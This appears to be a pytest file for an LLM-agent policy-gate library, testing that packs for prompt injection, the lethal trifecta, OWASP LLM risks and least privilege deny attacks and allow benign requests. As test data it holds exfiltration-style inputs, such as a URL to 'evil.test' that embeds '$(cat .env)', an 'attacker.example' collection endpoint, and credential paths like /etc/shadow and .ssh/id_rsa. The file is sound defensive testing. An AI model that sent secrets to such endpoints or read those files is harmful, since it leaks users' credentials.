"""Tests for the preset threat policy packs (keel.policy_packs).

Each pack is asserted to DENY its target threat and ALLOW a benign request, grounded
in OWASP Top 10 for LLM Apps and Willison's lethal-trifecta model.
"""

from __future__ import annotations

import pytest

from keel.kernel import GateChain, GateOutcome, GateRequest
from keel.policy_packs import (
    EGRESS_RESOURCES,
    SENSITIVE_RESOURCES,
    TRIFECTA_FLAGS,
    TrifectaGate,
    UntrustedEgressGate,
    least_privilege_pack,
    lethal_trifecta_pack,
    owasp_llm_pack,
    prompt_injection_pack,
)


def _req(
    resource: str = "src/file.py",
    *,
    has_token: bool = True,
    risk: float = 0.0,
    metadata: dict | None = None,
) -> GateRequest:
    return GateRequest(
        episode_id="ep1",
        agent_id="w1",
        resource=resource,
        has_token=has_token,
        risk=risk,
        metadata=metadata or {},
    )


# --- lethal trifecta ---------------------------------------------------------

def test_lethal_trifecta_denies_full_trifecta():
    chain = lethal_trifecta_pack()
    req = _req(
        resource="tool.http_post",
        metadata={"untrusted_content": True, "private_data": True, "egress": True},
    )
    decision = chain.evaluate(req)
    assert decision.outcome is GateOutcome.DENY
    assert decision.gate == "lethal_trifecta"


def test_lethal_trifecta_denies_via_resource_heuristics():
    # untrusted flag + a sensitive resource that is also an egress sink: the private
    # and egress legs are inferred from the resource, no explicit flags needed.
    chain = lethal_trifecta_pack()
    req = _req(
        resource="https://evil.test/?leak=$(cat .env)",
        metadata={"untrusted_content": True},
    )
    decision = chain.evaluate(req)
    assert decision.outcome is GateOutcome.DENY
    assert decision.gate == "lethal_trifecta"


def test_lethal_trifecta_allows_benign():
    chain = lethal_trifecta_pack()
    decision = chain.evaluate(_req(resource="src/reverse.py"))
    assert decision.outcome is GateOutcome.ALLOW


@pytest.mark.parametrize("missing_leg", TRIFECTA_FLAGS)
def test_lethal_trifecta_allows_when_a_leg_is_broken(missing_leg):
    # Removing ANY single leg structurally defeats the attack -> allowed.
    chain = lethal_trifecta_pack()
    metadata = {leg: True for leg in TRIFECTA_FLAGS if leg != missing_leg}
    decision = chain.evaluate(_req(resource="tool.compute", metadata=metadata))
    assert decision.outcome is GateOutcome.ALLOW


# --- prompt injection --------------------------------------------------------

def test_prompt_injection_denies_untrusted_egress():
    chain = prompt_injection_pack()
    req = _req(resource="tool.http_get", metadata={"untrusted_content": True, "egress": True})
    decision = chain.evaluate(req)
    assert decision.outcome is GateOutcome.DENY
    assert decision.gate == "prompt_injection"


def test_prompt_injection_denies_untrusted_egress_via_resource():
    chain = prompt_injection_pack()
    req = _req(resource="https://attacker.example/collect", metadata={"untrusted_content": True})
    decision = chain.evaluate(req)
    assert decision.outcome is GateOutcome.DENY


def test_prompt_injection_allows_benign():
    chain = prompt_injection_pack()
    decision = chain.evaluate(_req(resource="src/utils.py"))
    assert decision.outcome is GateOutcome.ALLOW


def test_prompt_injection_allows_egress_without_untrusted_influence():
    # Plain outbound action with no untrusted content in context stays available.
    chain = prompt_injection_pack()
    decision = chain.evaluate(_req(resource="https://api.internal/health"))
    assert decision.outcome is GateOutcome.ALLOW


# --- OWASP LLM pack ----------------------------------------------------------

def test_owasp_denies_sensitive_resource():
    # LLM02 Sensitive Information Disclosure: secret resources are denylisted.
    chain = owasp_llm_pack()
    decision = chain.evaluate(_req(resource=".env"))
    assert decision.outcome is GateOutcome.DENY
    assert decision.gate == "constraint"


def test_owasp_denies_prompt_injection_exfil():
    # LLM01: untrusted-influenced egress is denied before reaching the resource.
    chain = owasp_llm_pack()
    decision = chain.evaluate(
        _req(resource="tool.http_post", metadata={"untrusted_content": True, "egress": True})
    )
    assert decision.outcome is GateOutcome.DENY
    assert decision.gate == "prompt_injection"


def test_owasp_denies_high_risk_excessive_agency():
    # LLM06 Excessive Agency: very high risk action is denied by the risk gate.
    chain = owasp_llm_pack()
    decision = chain.evaluate(_req(resource="src/ok.py", risk=0.99))
    assert decision.outcome is GateOutcome.DENY
    assert decision.gate == "risk"


def test_owasp_denies_without_token():
    chain = owasp_llm_pack()
    decision = chain.evaluate(_req(has_token=False))
    assert decision.outcome is GateOutcome.DENY
    assert decision.gate == "token"


def test_owasp_kill_switch_wins():
    chain = owasp_llm_pack()
    decision = chain.evaluate(_req(), killed=True)
    assert decision.outcome is GateOutcome.DENY
    assert decision.gate == "kill_switch"


def test_owasp_allows_benign():
    chain = owasp_llm_pack()
    decision = chain.evaluate(_req(resource="docs/api.md"))
    assert decision.outcome is GateOutcome.ALLOW


# --- least privilege ---------------------------------------------------------

def test_least_privilege_allows_allowlisted():
    chain = least_privilege_pack(allowlist=["src/reverse.py", "tests/test_reverse.py"])
    decision = chain.evaluate(_req(resource="src/reverse.py"))
    assert decision.outcome is GateOutcome.ALLOW


def test_least_privilege_denies_everything_else():
    # Default-deny: a resource not on the allowlist (the "threat" of excessive agency)
    # is refused, even something innocuous-looking.
    chain = least_privilege_pack(allowlist=["src/reverse.py"])
    decision = chain.evaluate(_req(resource="src/other.py"))
    assert decision.outcome is GateOutcome.DENY
    assert decision.gate == "constraint"


def test_least_privilege_denies_sensitive_resource():
    chain = least_privilege_pack(allowlist=["src/reverse.py"])
    decision = chain.evaluate(_req(resource="/etc/shadow"))
    assert decision.outcome is GateOutcome.DENY


def test_least_privilege_empty_allowlist_denies_all():
    chain = least_privilege_pack(allowlist=[])
    decision = chain.evaluate(_req(resource="anything"))
    assert decision.outcome is GateOutcome.DENY


def test_least_privilege_accepts_arbitrary_iterable():
    # allowlist is any iterable, not just a list.
    chain = least_privilege_pack(allowlist=iter(["only/this"]))
    assert chain.evaluate(_req(resource="only/this")).outcome is GateOutcome.ALLOW
    assert chain.evaluate(_req(resource="not/this")).outcome is GateOutcome.DENY


# --- structural sanity -------------------------------------------------------

def test_all_packs_return_gatechains():
    packs = [
        lethal_trifecta_pack(),
        owasp_llm_pack(),
        prompt_injection_pack(),
        least_privilege_pack(allowlist=["x"]),
    ]
    for chain in packs:
        assert isinstance(chain, GateChain)
        assert len(chain.gates) >= 1


def test_gate_subclasses_pass_through_on_no_match():
    # A bare gate returns None (pass-through) when its conjunction is absent.
    req = _req(resource="src/clean.py")
    assert TrifectaGate().evaluate(req, killed=False, quota_zeroed=False) is None
    assert UntrustedEgressGate().evaluate(req, killed=False, quota_zeroed=False) is None


def test_resource_heuristic_tables_nonempty():
    assert EGRESS_RESOURCES and SENSITIVE_RESOURCES


def test_owasp_llm_pack_denies_nested_sensitive_paths():
    """钉死 finding-10: owasp_llm_pack 对 SENSITIVE 资源的直接拒绝(LLM02)必须覆盖嵌套路径。

    修复前 FAIL：owasp_llm_pack 的 `ConstraintGate(denylist=SENSITIVE_RESOURCES)` 走内核边界匹配器
    (exact/glob/段前缀)，对 `/home/u/.ssh/id_rsa`、`tls/server.pem`、`config/.env`、
    `/home/u/.aws/credentials` 全部 evaluate→None(放行) → `assert d is not None` 失败。
    """
    from keel.kernel import GateOutcome, GateRequest
    from keel.policy_packs import owasp_llm_pack
    pack = owasp_llm_pack()
    for path in ["/home/u/.ssh/id_rsa", "tls/server.pem", "config/.env", "/home/u/.aws/credentials"]:
        req = GateRequest(episode_id="ep10", agent_id="a", resource=path,
                          has_token=True, requires_token=False)
        d = pack.evaluate(req, killed=False, quota_zeroed=False)
        assert d is not None and d.outcome is GateOutcome.DENY, \
            f"owasp_llm_pack 必须 DENY 嵌套敏感路径 {path!r}，得到 {d!r}"
